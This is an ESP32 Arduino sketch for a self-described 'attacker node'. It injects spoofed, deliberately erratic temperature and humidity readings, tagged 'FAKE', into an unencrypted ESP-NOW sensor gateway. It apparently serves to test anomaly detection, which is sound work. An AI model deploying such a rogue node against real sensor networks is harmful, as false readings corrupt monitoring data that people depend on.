#include <esp_now.h>
#include <WiFi.h>

// ⚠️ Paste your Gateway's MAC here
uint8_t gatewayMAC[] = {0x70, 0x4B, 0xCA, 0x47, 0x00, 0x64};

typedef struct {
  char nodeID[10];
  float temperature;
  float humidity;
  uint32_t counter;
} SensorData;

SensorData myData;
esp_now_peer_info_t peerInfo;

// ✅ Correct signature for ESP32 core v3.x
void onSent(const wifi_tx_info_t *info, esp_now_send_status_t status) {
  Serial.print("Send: ");
  Serial.println(status == ESP_NOW_SEND_SUCCESS ? "OK" : "FAIL");
}

// Generates fake data — high variance, unnatural patterns
float fakeTemp(uint32_t count) {
  float base  = 25.0 + 15.0 * sin(count * 0.9);   // exaggerated sine swing
  float noise = (random(0, 1000) / 100.0) - 5.0;   // ±5°C random noise
  return base + noise;
}

float fakeHumidity() {
  return random(5, 98) + (random(0, 100) / 100.0);  // fully random, uncorrelated
}

void setup() {
  Serial.begin(115200);
  delay(1000);

  WiFi.mode(WIFI_STA);
  WiFi.disconnect();
  delay(100);

  randomSeed(esp_random());

  Serial.print("Attacker Node MAC: ");
  Serial.println(WiFi.macAddress());

  if (esp_now_init() != ESP_OK) {
    Serial.println("ESP-NOW init failed!");
    return;
  }

  esp_now_register_send_cb(onSent);

  memcpy(peerInfo.peer_addr, gatewayMAC, 6);
  peerInfo.channel = 0;
  peerInfo.encrypt = false;

  if (esp_now_add_peer(&peerInfo) != ESP_OK) {
    Serial.println("Failed to add peer!");
    return;
  }

  strcpy(myData.nodeID, "FAKE");
  myData.counter = 0;
  Serial.println("Attacker Node Ready!");
}

void loop() {
  delay(3000);

  myData.temperature = fakeTemp(myData.counter);
  myData.humidity    = fakeHumidity();
  myData.counter++;

  Serial.printf("[FAKE] Temp: %.2f C | Hum: %.2f%% | #%d\n",
                myData.temperature, myData.humidity, myData.counter);

  esp_now_send(gatewayMAC, (uint8_t *)&myData, sizeof(myData));
}